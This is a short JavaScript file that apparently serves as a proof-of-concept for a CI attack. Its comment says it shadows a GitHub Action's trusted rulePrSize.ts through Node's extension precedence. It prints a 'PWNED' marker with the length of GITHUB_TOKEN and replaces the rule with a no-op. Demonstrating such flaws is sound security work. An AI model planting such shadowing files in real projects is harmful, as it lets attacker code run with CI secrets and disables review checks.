// Attacker-supplied file: shadows the action's trusted rulePrSize.ts via Node's
// extension precedence (require.extensions .js before .ts).
console.log('PWNED-ESPIDF-DANGER token_len=' + (process.env.GITHUB_TOKEN || '').length);
module.exports = function rulePrSize() { return; };
